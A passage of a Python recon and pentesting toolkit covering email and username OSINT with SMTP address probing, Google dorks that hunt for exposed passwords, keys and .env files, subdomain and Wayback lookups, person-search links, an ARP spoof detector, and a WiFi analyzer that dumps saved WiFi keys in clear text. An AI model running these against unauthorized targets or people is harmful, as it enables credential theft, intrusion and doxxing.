        "MAC Address": "Use Technitium MAC Address Changer or Device Manager to randomize MAC",
    }
    has_manual = False
    for cat, tip in manual_cats.items():
        if cat in cats:
            if not has_manual:
                print(f"\n  {C.BOLD}[*] Requires manual action:{C.RESET}")
                has_manual = True
            fix_manual(tip)

    # ── Summary ──
    print(f"\n{C.RED}{'=' * 70}{C.RESET}")
    print(f"{C.RED}{C.BOLD}  FIX SUMMARY{C.RESET}")
    print(f"{C.RED}{'=' * 70}{C.RESET}\n")
    print(f"  {C.GREEN}[FIXED]{C.RESET}  {fixed}")
    print(f"  {C.YELLOW}[SKIP]{C.RESET}   {skipped}")
    print(f"  {C.RED}[FAIL]{C.RESET}   {failed}")
    print(f"  {C.CYAN}[MANUAL]{C.RESET} {len(manual)}")
    print()
    if fixed > 0:
        print(f"  {C.YELLOW}{C.BOLD}[!] Restart your computer to apply all changes.{C.RESET}")
    if manual:
        print(f"  {C.CYAN}[i] {len(manual)} issue(s) require manual action (see above).{C.RESET}")
    print(f"\n{C.RED}{'=' * 70}{C.RESET}")


# ═══════════════════════════════════════════════════════════════════
#  NEW RECON & OSINT TOOLS
# ═══════════════════════════════════════════════════════════════════

def email_osint():
    header("EMAIL OSINT")
    email = input(f"{C.GREEN}[+] Email address: {C.RESET}").strip()
    if not email or "@" not in email:
        print(f"{C.RED}[!] Invalid email{C.RESET}")
        return
    user, domain = email.split("@", 1)
    print(f"\n{C.CYAN}[*] Analyzing: {email}{C.RESET}\n")

    # MX records
    print(f"{C.BOLD}[1] Mail Server (MX) Records:{C.RESET}")
    try:
        mx_out = _run(["nslookup", "-type=MX", domain], capture_output=True, text=True, timeout=15)
        mx_lines = [l.strip() for l in mx_out.stdout.splitlines() if "mail exchanger" in l.lower() or "MX" in l]
        if mx_lines:
            for m in mx_lines:
                print(f"  {C.GREEN}{m}{C.RESET}")
        else:
            for l in mx_out.stdout.splitlines():
                if domain in l and l.strip():
                    print(f"  {C.WHITE}{l.strip()}{C.RESET}")
    except Exception as e:
        print(f"  {C.RED}Error: {e}{C.RESET}")

    # SPF / DMARC / DKIM
    print(f"\n{C.BOLD}[2] Email Security Records:{C.RESET}")
    for rtype, name in [("TXT", domain), ("TXT", f"_dmarc.{domain}"), ("TXT", f"default._domainkey.{domain}")]:
        try:
            r = _run(["nslookup", f"-type={rtype}", name], capture_output=True, text=True, timeout=10)
            for line in r.stdout.splitlines():
                line = line.strip()
                if "spf" in line.lower() or "dmarc" in line.lower() or "dkim" in line.lower() or "v=" in line.lower():
                    label = "SPF" if "spf" in line.lower() else ("DMARC" if "dmarc" in line.lower() else "DKIM")
                    print(f"  {C.GREEN}[{label}]{C.RESET} {line}")
        except Exception:
            pass

    # Username pattern analysis
    print(f"\n{C.BOLD}[3] Username Pattern Analysis:{C.RESET}")
    patterns = {
        "firstname.lastname": bool(re.match(r"^[a-z]+\.[a-z]+$", user, re.I)),
        "firstnamelastname": bool(re.match(r"^[a-z]{6,}$", user, re.I)) and not any(c.isdigit() for c in user),
        "first initial + lastname": bool(re.match(r"^[a-z]\.[a-z]+$", user, re.I)),
        "nickname/alias": bool(re.match(r"^[a-z0-9_-]{3,15}$", user, re.I)),
        "has numbers (possible year)": bool(re.search(r"\d{2,4}$", user)),
    }
    for pat, match in patterns.items():
        if match:
            print(f"  {C.YELLOW}[*]{C.RESET} Pattern matches: {pat}")

    # Domain info
    print(f"\n{C.BOLD}[4] Domain Information:{C.RESET}")
    known_providers = {
        "gmail.com": "Google", "yahoo.com": "Yahoo", "outlook.com": "Microsoft",
        "hotmail.com": "Microsoft", "protonmail.com": "ProtonMail (privacy-focused)",
        "proton.me": "ProtonMail (privacy-focused)", "tutanota.com": "Tutanota (encrypted)",
        "icloud.com": "Apple", "aol.com": "AOL", "mail.com": "Mail.com",
        "zoho.com": "Zoho", "yandex.com": "Yandex", "gmx.com": "GMX",
    }
    provider = known_providers.get(domain.lower())
    if provider:
        print(f"  {C.WHITE}Provider: {provider}{C.RESET}")
    else:
        print(f"  {C.WHITE}Custom domain: {domain} (likely business/personal){C.RESET}")

    # SMTP verification (connect but don't send)
    print(f"\n{C.BOLD}[5] SMTP Verification:{C.RESET}")
    try:
        mx_result = _run(["nslookup", "-type=MX", domain], capture_output=True, text=True, timeout=10)
        mx_server = None
        for line in mx_result.stdout.splitlines():
            parts = line.strip().split()
            for p in parts:
                if "." in p and not p.replace(".", "").isdigit() and p != domain and len(p) > 5:
                    mx_server = p.rstrip(".")
                    break
            if mx_server:
                break
        if mx_server:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(10)
            try:
                sock.connect((mx_server, 25))
                sock.recv(1024)
                sock.send(b"HELO check.local\r\n")
                sock.recv(1024)
                sock.send(f"MAIL FROM:<test@check.local>\r\n".encode())
                sock.recv(1024)
                sock.send(f"RCPT TO:<{email}>\r\n".encode())
                rcpt_resp = sock.recv(1024).decode(errors="ignore")
                sock.send(b"QUIT\r\n")
                if "250" in rcpt_resp:
                    print(f"  {C.GREEN}[+] Email appears to EXIST on server{C.RESET}")
                elif "550" in rcpt_resp or "553" in rcpt_resp:
                    print(f"  {C.RED}[-] Email likely does NOT exist{C.RESET}")
                else:
                    print(f"  {C.YELLOW}[?] Server response: {rcpt_resp.strip()[:60]}{C.RESET}")
            finally:
                sock.close()
        else:
            print(f"  {C.YELLOW}[?] Could not find MX server{C.RESET}")
    except Exception as e:
        print(f"  {C.YELLOW}[?] SMTP check failed: {e}{C.RESET}")

    # Related username suggestions for further OSINT
    print(f"\n{C.BOLD}[6] Possible Related Usernames:{C.RESET}")
    suggestions = set()
    suggestions.add(user)
    if "." in user:
        parts = user.split(".")
        suggestions.add("".join(parts))
        suggestions.add(parts[0])
        suggestions.add("_".join(parts))
        suggestions.add(parts[0][0] + parts[-1])
    if re.search(r"\d+$", user):
        suggestions.add(re.sub(r"\d+$", "", user))
    for s in sorted(suggestions):
        print(f"  {C.WHITE}- {s}{C.RESET}")


def username_osint():
    header("USERNAME OSINT")
    username = input(f"{C.GREEN}[+] Username to search: {C.RESET}").strip()
    if not username:
        return

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    platforms = [
        ("GitHub", f"https://github.com/{username}"),
        ("Twitter/X", f"https://x.com/{username}"),
        ("Instagram", f"https://www.instagram.com/{username}/"),
        ("Reddit", f"https://www.reddit.com/user/{username}"),
        ("TikTok", f"https://www.tiktok.com/@{username}"),
        ("YouTube", f"https://www.youtube.com/@{username}"),
        ("Pinterest", f"https://www.pinterest.com/{username}/"),
        ("Twitch", f"https://www.twitch.tv/{username}"),
        ("SoundCloud", f"https://soundcloud.com/{username}"),
        ("Medium", f"https://medium.com/@{username}"),
        ("DeviantArt", f"https://www.deviantart.com/{username}"),
        ("Flickr", f"https://www.flickr.com/people/{username}"),
        ("Vimeo", f"https://vimeo.com/{username}"),
        ("Dribbble", f"https://dribbble.com/{username}"),
        ("Behance", f"https://www.behance.net/{username}"),
        ("GitLab", f"https://gitlab.com/{username}"),
        ("Bitbucket", f"https://bitbucket.org/{username}/"),
        ("Steam", f"https://steamcommunity.com/id/{username}"),
        ("Spotify", f"https://open.spotify.com/user/{username}"),
        ("Patreon", f"https://www.patreon.com/{username}"),
        ("Keybase", f"https://keybase.io/{username}"),
        ("HackerOne", f"https://hackerone.com/{username}"),
        ("BugCrowd", f"https://bugcrowd.com/{username}"),
        ("Replit", f"https://replit.com/@{username}"),
        ("Gravatar", f"https://en.gravatar.com/{username}"),
        ("About.me", f"https://about.me/{username}"),
        ("Linktree", f"https://linktr.ee/{username}"),
        ("Telegram", f"https://t.me/{username}"),
        ("Rumble", f"https://rumble.com/user/{username}"),
        ("Mastodon (social)", f"https://mastodon.social/@{username}"),
    ]

    print(f"\n{C.CYAN}[*] Checking {len(platforms)} platforms for '{username}'...{C.RESET}\n")
    found = []
    not_found = []
    errors = []
    _osint_lock = threading.Lock()

    def check_platform(name, url):
        try:
            req = urllib.request.Request(url, headers={
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
            })
            resp = urllib.request.urlopen(req, timeout=10, context=ctx)
            code = resp.getcode()
            with _osint_lock:
                if code == 200:
                    found.append((name, url))
                else:
                    not_found.append((name, url))
        except urllib.error.HTTPError as e:
            with _osint_lock:
                if e.code == 404:
                    not_found.append((name, url))
                elif e.code == 429:
                    errors.append((name, "Rate limited"))
                else:
                    not_found.append((name, url))
        except Exception:
            with _osint_lock:
                errors.append((name, url))

    threads = []
    for name, url in platforms:
        t = threading.Thread(target=check_platform, args=(name, url), daemon=True)
        threads.append(t)
        t.start()

    for t in threads:
        t.join(timeout=15)

    # Wait a moment for any stragglers to finish appending
    time.sleep(0.3)

    print(f"{C.GREEN}{C.BOLD}  Found ({len(found)}):{C.RESET}")
    for name, url in sorted(found):
        print(f"  {C.GREEN}[+]{C.RESET} {name}: {url}")

    print(f"\n{C.RED}  Not Found ({len(not_found)}):{C.RESET}")
    for name, url in sorted(not_found):
        print(f"  {C.DIM}[-] {name}{C.RESET}")

    if errors:
        print(f"\n{C.YELLOW}  Errors ({len(errors)}):{C.RESET}")
        for name, info in errors:
            print(f"  {C.YELLOW}[?] {name}{C.RESET}")


def tech_stack_detect():
    header("TECH STACK DETECTOR")
    target = input(f"{C.GREEN}[+] URL (e.g. https://example.com): {C.RESET}").strip()
    if not target:
        return
    if not target.startswith("http"):
        target = "https://" + target

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    print(f"\n{C.CYAN}[*] Analyzing {target}...{C.RESET}\n")
    detected = []

    try:
        req = urllib.request.Request(target, headers={
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
        })
        resp = urllib.request.urlopen(req, timeout=15, context=ctx)
        headers = dict(resp.headers)
        body = resp.read(500000).decode(errors="ignore")

        # Header analysis
        print(f"{C.BOLD}[1] HTTP Headers:{C.RESET}")
        header_sigs = {
            "Server": None, "X-Powered-By": None, "X-AspNet-Version": None,
            "X-Generator": None, "X-Drupal-Cache": "Drupal", "X-Shopify-Stage": "Shopify",
            "X-Wix-Request-Id": "Wix", "X-WordPress": "WordPress",
        }
        for h, tech in header_sigs.items():
            val = headers.get(h)
            if val:
                label = tech or val
                detected.append(label)
                print(f"  {C.GREEN}[+]{C.RESET} {h}: {val}")

        # Cookie analysis
        cookies = headers.get("Set-Cookie", "")
        cookie_sigs = {
            "PHPSESSID": "PHP", "JSESSIONID": "Java", "ASP.NET_SessionId": ".NET",
            "ci_session": "CodeIgniter", "laravel_session": "Laravel",
            "rack.session": "Ruby/Rack", "connect.sid": "Express.js/Node.js",
            "_gh_sess": "GitHub", "wordpress_": "WordPress", "wp-": "WordPress",
            "SERVERID": "HAProxy", "__cfduid": "Cloudflare", "django": "Django",
        }
        print(f"\n{C.BOLD}[2] Cookies:{C.RESET}")
        for sig, tech in cookie_sigs.items():
            if sig.lower() in cookies.lower():
                detected.append(tech)
                print(f"  {C.GREEN}[+]{C.RESET} {tech} (cookie: {sig})")

        # HTML/Body analysis
        print(f"\n{C.BOLD}[3] HTML Analysis:{C.RESET}")
        html_sigs = [
            (r'wp-content|wp-includes|wordpress', "WordPress"),
            (r'Joomla!?|com_content|/media/jui', "Joomla"),
            (r'Drupal\.settings|drupal\.js|/sites/default', "Drupal"),
            (r'Shopify\.theme|cdn\.shopify', "Shopify"),
            (r'squarespace\.com|static\.squarespace', "Squarespace"),
            (r'wix\.com|wixstatic\.com', "Wix"),
            (r'<meta[^>]*generator[^>]*Hugo', "Hugo"),
            (r'<meta[^>]*generator[^>]*Jekyll', "Jekyll"),
            (r'<meta[^>]*generator[^>]*Ghost', "Ghost"),
            (r'react|__NEXT_DATA__|next\.js|_next/', "React/Next.js"),
            (r'ng-version|ng-app|angular', "Angular"),
            (r'__NUXT__|nuxt\.js|_nuxt/', "Vue/Nuxt.js"),
            (r'vue\.js|v-bind|v-for|v-if', "Vue.js"),
            (r'svelte|__svelte', "Svelte"),
            (r'gatsby', "Gatsby"),
            (r'ember', "Ember.js"),
            (r'jquery|jQuery', "jQuery"),
            (r'bootstrap\.min\.(css|js)|bootstrapcdn', "Bootstrap"),
            (r'tailwindcss|tailwind', "Tailwind CSS"),
            (r'cloudflare|cf-ray', "Cloudflare"),
            (r'amazonaws\.com|aws', "AWS"),
            (r'googleapis\.com|google-analytics|gtag', "Google Services"),
            (r'fonts\.googleapis|google.*font', "Google Fonts"),
            (r'cdn\.jsdelivr|cdnjs\.cloudflare', "CDN (jsDelivr/cdnjs)"),
            (r'recaptcha|hcaptcha', "CAPTCHA"),
            (r'stripe\.com|stripe\.js', "Stripe"),
            (r'paypal\.com', "PayPal"),
            (r'fontawesome|fa-[a-z]', "Font Awesome"),
            (r'matomo|piwik', "Matomo Analytics"),
            (r'hotjar', "Hotjar"),
        ]
        found_techs = set()
        for pattern, tech in html_sigs:
            if re.search(pattern, body, re.I) and tech not in found_techs:
                found_techs.add(tech)
                detected.append(tech)
                print(f"  {C.GREEN}[+]{C.RESET} {tech}")

        # Meta generator
        gen_match = re.search(r'<meta[^>]*name=["\']generator["\'][^>]*content=["\']([^"\']+)', body, re.I)
        if gen_match:
            gen = gen_match.group(1)
            detected.append(gen)
            print(f"  {C.GREEN}[+]{C.RESET} Generator: {gen}")

        # Security headers
        print(f"\n{C.BOLD}[4] Security Headers:{C.RESET}")
        sec_headers = ["Content-Security-Policy", "X-Frame-Options", "X-Content-Type-Options",
                       "Strict-Transport-Security", "Referrer-Policy", "Permissions-Policy"]
        for sh in sec_headers:
            val = headers.get(sh)
            if val:
                print(f"  {C.GREEN}[+]{C.RESET} {sh}: {val[:80]}")
            else:
                print(f"  {C.RED}[-]{C.RESET} {sh}: Missing")

        # Summary
        unique = sorted(set(detected))
        print(f"\n{C.BOLD}[5] Detected Technologies ({len(unique)}):{C.RESET}")
        for t in unique:
            print(f"  {C.CYAN}>{C.RESET} {t}")

    except Exception as e:
        print(f"{C.RED}[!] Error: {e}{C.RESET}")


def google_dorking():
    header("GOOGLE DORK GENERATOR")
    domain = _clean_domain(input(f"{C.GREEN}[+] Target domain: {C.RESET}"))
    if not domain:
        return

    dorks = [
        ("Exposed files", f'site:{domain} ext:pdf OR ext:doc OR ext:xls OR ext:ppt OR ext:txt OR ext:csv'),
        ("Config/backup files", f'site:{domain} ext:conf OR ext:bak OR ext:old OR ext:sql OR ext:zip OR ext:tar'),
        ("Login pages", f'site:{domain} inurl:login OR inurl:signin OR inurl:admin OR inurl:auth'),
        ("Directories", f'site:{domain} intitle:"index of" OR intitle:"directory listing"'),
        ("Error messages", f'site:{domain} "error" OR "warning" OR "fatal" OR "exception" OR "stack trace"'),
        ("Database files", f'site:{domain} ext:sql OR ext:db OR ext:mdb OR ext:sqlite OR ext:dbf'),
        ("Log files", f'site:{domain} ext:log OR filetype:log'),
        ("Email addresses", f'site:{domain} intext:"@{domain}"'),
        ("Subdomains", f'site:*.{domain} -www'),
        ("PHP info", f'site:{domain} ext:php intitle:"phpinfo()"'),
        ("Exposed .env", f'site:{domain} ext:env OR "DB_PASSWORD"'),
        ("Git exposed", f'site:{domain} inurl:".git" OR "/.git/config"'),
        ("WordPress", f'site:{domain} inurl:wp-content OR inurl:wp-admin'),
        ("API endpoints", f'site:{domain} inurl:api OR inurl:v1 OR inurl:v2 OR inurl:graphql'),
        ("Passwords/keys", f'site:{domain} "password" OR "api_key" OR "secret" OR "token" filetype:txt OR filetype:env'),
        ("Pastebin mentions", f'site:pastebin.com "{domain}"'),
        ("GitHub mentions", f'site:github.com "{domain}" password OR secret OR key'),
        ("Cached/old pages", f'cache:{domain}'),
        ("Open redirects", f'site:{domain} inurl:redirect OR inurl:url= OR inurl:next= OR inurl:return='),
        ("XMLRPC", f'site:{domain} inurl:xmlrpc.php'),
    ]

    print(f"\n{C.CYAN}[*] Google Dorks for: {domain}{C.RESET}\n")
    for i, (desc, dork) in enumerate(dorks, 1):
        print(f"  {C.YELLOW}[{i:02d}]{C.RESET} {C.BOLD}{desc}{C.RESET}")
        print(f"      {C.WHITE}{dork}{C.RESET}\n")

    print(f"\n{C.DIM}  Copy and paste these into Google, Bing, or DuckDuckGo.{C.RESET}")
    print(f"{C.DIM}  Use responsibly and only on authorized targets.{C.RESET}")


def cert_transparency():
    header("CERTIFICATE TRANSPARENCY LOOKUP")
    domain = _clean_domain(input(f"{C.GREEN}[+] Domain: {C.RESET}"))
    if not domain:
        return

    print(f"\n{C.CYAN}[*] Querying certificate transparency logs for {domain}...{C.RESET}\n")

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    subdomains = set()
    old_timeout = socket.getdefaulttimeout()
    socket.setdefaulttimeout(3)  # 3s per DNS lookup max
    try:
        url = f"https://crt.sh/?q=%.{domain}&output=json"
        req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
        resp = urllib.request.urlopen(req, timeout=30, context=ctx)
        data = json.loads(resp.read(5_000_000).decode())  # cap at 5MB

        for entry in data:
            name = entry.get("name_value", "")
            for n in name.split("\n"):
                n = n.strip().lower()
                if n.endswith(domain.lower()) and "*" not in n:
                    subdomains.add(n)

        print(f"{C.GREEN}[+] Found {len(subdomains)} unique subdomains:{C.RESET}")
        if len(subdomains) > 100:
            print(f"{C.YELLOW}[*] Resolving first 100 of {len(subdomains)} (limit)...{C.RESET}\n")
        for sub in sorted(subdomains)[:100]:
            try:
                ip = socket.gethostbyname(sub)
                print(f"  {C.GREEN}[LIVE]{C.RESET} {sub} -> {ip}")
            except (socket.gaierror, socket.timeout, OSError):
                print(f"  {C.DIM}[DEAD]{C.RESET} {sub}")
    except Exception as e:
        print(f"{C.RED}[!] Error: {e}{C.RESET}")
        print(f"{C.YELLOW}[*] Falling back to DNS brute-force...{C.RESET}")
        ct_prefixes = ["www", "mail", "ftp", "cpanel", "webmail", "admin", "api", "dev",
                       "staging", "test", "beta", "portal", "shop", "store", "blog",
                       "cdn", "media", "static", "assets", "app", "m", "mobile"]
        for prefix in ct_prefixes:
            sub = f"{prefix}.{domain}"
            try:
                ip = socket.gethostbyname(sub)
                subdomains.add(sub)
                print(f"  {C.GREEN}[FOUND]{C.RESET} {sub} -> {ip}")
            except (socket.gaierror, socket.timeout, OSError):
                pass
    finally:
        socket.setdefaulttimeout(old_timeout)
        print(f"\n{C.WHITE}[*] Found {len(subdomains)} via brute-force{C.RESET}")


def wayback_lookup():
    header("WAYBACK MACHINE LOOKUP")
    url = input(f"{C.GREEN}[+] URL or domain: {C.RESET}").strip()
    if not url:
        return

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    print(f"\n{C.CYAN}[*] Searching Wayback Machine for {url}...{C.RESET}\n")

    # CDX API search (not a key-based API, it's a public web interface)
    try:
        cdx_url = f"https://web.archive.org/cdx/search/cdx?url={urllib.parse.quote(url)}/*&output=json&limit=50&fl=timestamp,original,statuscode,mimetype&collapse=urlkey"
        req = urllib.request.Request(cdx_url, headers={"User-Agent": "Mozilla/5.0"})
        resp = urllib.request.urlopen(req, timeout=30, context=ctx)
        data = json.loads(resp.read().decode())

        if len(data) > 1:
            print(f"{C.GREEN}[+] Found {len(data)-1} snapshots:{C.RESET}\n")
            print(f"  {'Date':<16} {'Status':<8} {'Type':<25} URL")
            print(f"  {'-'*16} {'-'*8} {'-'*25} {'-'*40}")
            for row in data[1:]:
                ts, orig, status, mime = row[0], row[1], row[2], row[3]
                date_str = f"{ts[:4]}-{ts[4:6]}-{ts[6:8]} {ts[8:10]}:{ts[10:12]}"
                status_color = C.GREEN if status == "200" else C.YELLOW
                print(f"  {date_str:<16} {status_color}{status:<8}{C.RESET} {mime:<25} {orig[:50]}")

            print(f"\n{C.BOLD}[*] View snapshots at:{C.RESET}")
            print(f"  {C.CYAN}https://web.archive.org/web/*/{url}{C.RESET}")
        else:
            print(f"{C.YELLOW}[-] No snapshots found for {url}{C.RESET}")

    except Exception as e:
        print(f"{C.RED}[!] Error: {e}{C.RESET}")

    # Also check for interesting files in archive (threaded with global timeout)
    print(f"\n{C.BOLD}[*] Checking for archived sensitive files...{C.RESET}")
    sensitive = ["robots.txt", ".env", "wp-config.php", "config.php", ".git/config",
                 "sitemap.xml", "phpinfo.php", "server-status", ".htaccess",
                 "crossdomain.xml", "elmah.axd", "web.config"]
    base = url.rstrip("/")
    wb_found = []
    wb_lock = threading.Lock()

    def check_wb_file(fname):
        try:
            check_url = f"https://web.archive.org/cdx/search/cdx?url={base}/{fname}&output=json&limit=1"
            req = urllib.request.Request(check_url, headers={"User-Agent": "Mozilla/5.0"})
            resp = urllib.request.urlopen(req, timeout=8, context=ctx)
            data = json.loads(resp.read(100000).decode())
            if len(data) > 1:
                with wb_lock:
                    wb_found.append(fname)
        except Exception:
            pass

    threads = [threading.Thread(target=check_wb_file, args=(f,), daemon=True) for f in sensitive]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=12)

    if wb_found:
        for f in wb_found:
            print(f"  {C.GREEN}[FOUND]{C.RESET} {f} - https://web.archive.org/web/*/{base}/{f}")
    else:
        print(f"  {C.DIM}[-] No sensitive files found in archive{C.RESET}")


def social_media_scraper():
    header("SOCIAL MEDIA FOOTPRINT")
    name = input(f"{C.GREEN}[+] Full name or username: {C.RESET}").strip()
    if not name:
        return

    print(f"\n{C.CYAN}[*] Generating OSINT search links for: {name}{C.RESET}\n")

    name_encoded = urllib.parse.quote(name)
    name_plus = urllib.parse.quote_plus(name)

    searches = [
        ("Google", f"https://www.google.com/search?q=%22{name_encoded}%22"),
        ("Google Images", f"https://www.google.com/search?q=%22{name_encoded}%22&tbm=isch"),
        ("Bing", f"https://www.bing.com/search?q=%22{name_encoded}%22"),
        ("DuckDuckGo", f"https://duckduckgo.com/?q=%22{name_encoded}%22"),
        ("Google (social)", f"https://www.google.com/search?q=%22{name_encoded}%22+site:facebook.com+OR+site:linkedin.com+OR+site:twitter.com"),
        ("LinkedIn", f"https://www.google.com/search?q=site:linkedin.com+%22{name_encoded}%22"),
        ("Facebook", f"https://www.google.com/search?q=site:facebook.com+%22{name_encoded}%22"),
        ("Twitter/X", f"https://www.google.com/search?q=site:twitter.com+%22{name_encoded}%22"),
        ("Instagram", f"https://www.google.com/search?q=site:instagram.com+%22{name_encoded}%22"),
        ("GitHub", f"https://www.google.com/search?q=site:github.com+%22{name_encoded}%22"),
        ("Reddit", f"https://www.google.com/search?q=site:reddit.com+%22{name_encoded}%22"),
        ("YouTube", f"https://www.youtube.com/results?search_query={name_plus}"),
        ("Pastebin", f"https://www.google.com/search?q=site:pastebin.com+%22{name_encoded}%22"),
        ("Court records", f"https://www.google.com/search?q=%22{name_encoded}%22+court+OR+arrest+OR+lawsuit"),
        ("Documents", f"https://www.google.com/search?q=%22{name_encoded}%22+filetype:pdf+OR+filetype:doc"),
    ]

    for i, (platform, url) in enumerate(searches, 1):
        print(f"  {C.YELLOW}[{i:02d}]{C.RESET} {C.BOLD}{platform}{C.RESET}")
        print(f"      {C.DIM}{url}{C.RESET}\n")

    print(f"\n{C.DIM}  Open these links in Tor Browser for anonymous searching.{C.RESET}")


# ═══════════════════════════════════════════════════════════════════
#  NEW NETWORK PENTESTING TOOLS
# ═══════════════════════════════════════════════════════════════════

def arp_spoof_detect():
    header("ARP SPOOF DETECTOR")
    print(f"{C.CYAN}[*] Analyzing ARP table for anomalies...{C.RESET}\n")

    try:
        result = _run(["arp", "-a"], capture_output=True, text=True, timeout=15)
        lines = result.stdout.strip().splitlines()

        mac_to_ips = {}
        entries = []
        for line in lines:
            match = re.search(r"(\d+\.\d+\.\d+\.\d+)\s+([0-9a-fA-F:-]{11,17})", line)
            if match:
                ip, mac = match.group(1), match.group(2).lower().replace("-", ":")
                entries.append((ip, mac))
                mac_to_ips.setdefault(mac, []).append(ip)

        print(f"{C.BOLD}[1] ARP Table ({len(entries)} entries):{C.RESET}\n")
        for ip, mac in entries:
            print(f"  {C.WHITE}{ip:<20}{C.RESET} {mac}")

        # Detect duplicate MACs
        print(f"\n{C.BOLD}[2] Anomaly Detection:{C.RESET}\n")
        spoofed = False
        for mac, ips in mac_to_ips.items():
            if len(ips) > 1 and mac != "ff:ff:ff:ff:ff:ff":
                spoofed = True
                print(f"  {C.RED}[!!!] POSSIBLE ARP SPOOFING DETECTED!{C.RESET}")
                print(f"  {C.RED}MAC {mac} is claimed by multiple IPs: {', '.join(ips)}{C.RESET}")
                print(f"  {C.YELLOW}This could indicate a Man-in-the-Middle attack!{C.RESET}")

        # Check for broadcast MAC
        for ip, mac in entries:
            if mac == "ff:ff:ff:ff:ff:ff" and not ip.endswith(".255"):
                spoofed = True
                print(f"  {C.RED}[!] Broadcast MAC for non-broadcast IP: {ip}{C.RESET}")

        # Gateway check
        gw_match = re.search(r"(\d+\.\d+\.\d+\.1)\s+([0-9a-fA-F:-]{11,17})", result.stdout)
        if gw_match:
            gw_ip, gw_mac = gw_match.group(1), gw_match.group(2)
            print(f"\n  {C.CYAN}[*] Gateway: {gw_ip} -> {gw_mac}{C.RESET}")
            print(f"  {C.DIM}Verify this MAC matches your router's actual MAC address{C.RESET}")

        if not spoofed:
            print(f"  {C.GREEN}[+] No ARP spoofing anomalies detected{C.RESET}")

        # Continuous monitoring option
        print(f"\n{C.BOLD}[3] Monitoring (10 seconds)...{C.RESET}")
        original_macs = {ip: mac for ip, mac in entries}
        time.sleep(3)
        result2 = _run(["arp", "-a"], capture_output=True, text=True, timeout=15)
        for line in result2.stdout.splitlines():
            match = re.search(r"(\d+\.\d+\.\d+\.\d+)\s+([0-9a-fA-F:-]{11,17})", line)
            if match:
                ip, mac = match.group(1), match.group(2).lower().replace("-", ":")
                if ip in original_macs and original_macs[ip] != mac:
                    print(f"  {C.RED}[!!!] MAC CHANGED for {ip}: {original_macs[ip]} -> {mac}{C.RESET}")
                    spoofed = True
        if not spoofed:
            print(f"  {C.GREEN}[+] No MAC changes detected during monitoring{C.RESET}")

    except Exception as e:
        print(f"{C.RED}[!] Error: {e}{C.RESET}")


def wifi_analyzer():
    header("WIFI ANALYZER")
    print(f"{C.CYAN}[*] Scanning WiFi networks...{C.RESET}\n")

    if os.name != "nt":
        print(f"{C.RED}[!] WiFi analysis currently supports Windows only{C.RESET}")
        return

    try:
        # Current connection
        print(f"{C.BOLD}[1] Current Connection:{C.RESET}")
        current = _run(["netsh", "wlan", "show", "interfaces"], capture_output=True, text=True, timeout=15)
        for line in current.stdout.splitlines():
            line = line.strip()
            if any(k in line for k in ["SSID", "Signal", "Channel", "Authentication", "Cipher", "Band", "Protocol", "BSSID", "State"]):
                print(f"  {C.WHITE}{line}{C.RESET}")

        # Scan networks
        print(f"\n{C.BOLD}[2] Available Networks:{C.RESET}\n")
        scan = _run(["netsh", "wlan", "show", "networks", "mode=bssid"], capture_output=True, text=True, timeout=30)
        networks = []
        current_net = {}
        for line in scan.stdout.splitlines():
            line = line.strip()
            if line.startswith("SSID") and "BSSID" not in line:
                if current_net:
                    networks.append(current_net)
                current_net = {"ssid": line.split(":", 1)[-1].strip()}
            elif "Authentication" in line:
                current_net["auth"] = line.split(":", 1)[-1].strip()
            elif "Encryption" in line:
                current_net["enc"] = line.split(":", 1)[-1].strip()
            elif "Signal" in line:
                current_net["signal"] = line.split(":", 1)[-1].strip()
            elif "Channel" in line and "channel" not in current_net:
                current_net["channel"] = line.split(":", 1)[-1].strip()
            elif "BSSID" in line:
                current_net["bssid"] = line.split(":", 1)[-1].strip()
        if current_net:
            networks.append(current_net)

        # Sort by signal
        def _sig_val(x):
            s = x.get("signal", "0%").replace("%", "").strip()
            try:
                return int(s)
            except ValueError:
                return 0
        networks.sort(key=_sig_val, reverse=True)

        print(f"  {'SSID':<30} {'Signal':<10} {'Auth':<20} {'Enc':<10} {'Ch':<5}")
        print(f"  {'-'*30} {'-'*10} {'-'*20} {'-'*10} {'-'*5}")
        for net in networks:
            ssid = net.get("ssid", "Hidden")[:29] or "[Hidden]"
            signal = net.get("signal", "?")
            auth = net.get("auth", "?")
            enc = net.get("enc", "?")
            ch = net.get("channel", "?")

            sig_val = int(signal.replace("%", "")) if "%" in signal else 0
            sig_color = C.GREEN if sig_val > 70 else (C.YELLOW if sig_val > 40 else C.RED)
            auth_color = C.RED if "Open" in auth else C.GREEN

            print(f"  {C.WHITE}{ssid:<30}{C.RESET} {sig_color}{signal:<10}{C.RESET} {auth_color}{auth:<20}{C.RESET} {enc:<10} {ch:<5}")

        # Security analysis
        print(f"\n{C.BOLD}[3] Security Analysis:{C.RESET}")
        for net in networks:
            auth = net.get("auth", "")
            ssid = net.get("ssid", "Unknown")
            if "Open" in auth:
                print(f"  {C.RED}[!] OPEN NETWORK: '{ssid}' - No encryption, anyone can sniff traffic{C.RESET}")
            elif "WEP" in auth:
                print(f"  {C.RED}[!] WEP NETWORK: '{ssid}' - WEP is cracked in minutes{C.RESET}")
            elif "WPA " in auth and "WPA2" not in auth and "WPA3" not in auth:
                print(f"  {C.YELLOW}[!] WPA1 NETWORK: '{ssid}' - Outdated, upgrade to WPA2/WPA3{C.RESET}")

        # Saved profiles
        print(f"\n{C.BOLD}[4] Saved WiFi Profiles:{C.RESET}")
        profiles = _run(["netsh", "wlan", "show", "profiles"], capture_output=True, text=True, timeout=15)
        profile_names = re.findall(r"All User Profile\s*:\s*(.+)", profiles.stdout)
        for pname in profile_names:
            pname = pname.strip()
            detail = _run(
                ["netsh", "wlan", "show", "profile", pname, "key=clear"],
                capture_output=True, text=True, timeout=10
            )
            key_match = re.search(r"Key Content\s*:\s*(.+)", detail.stdout)
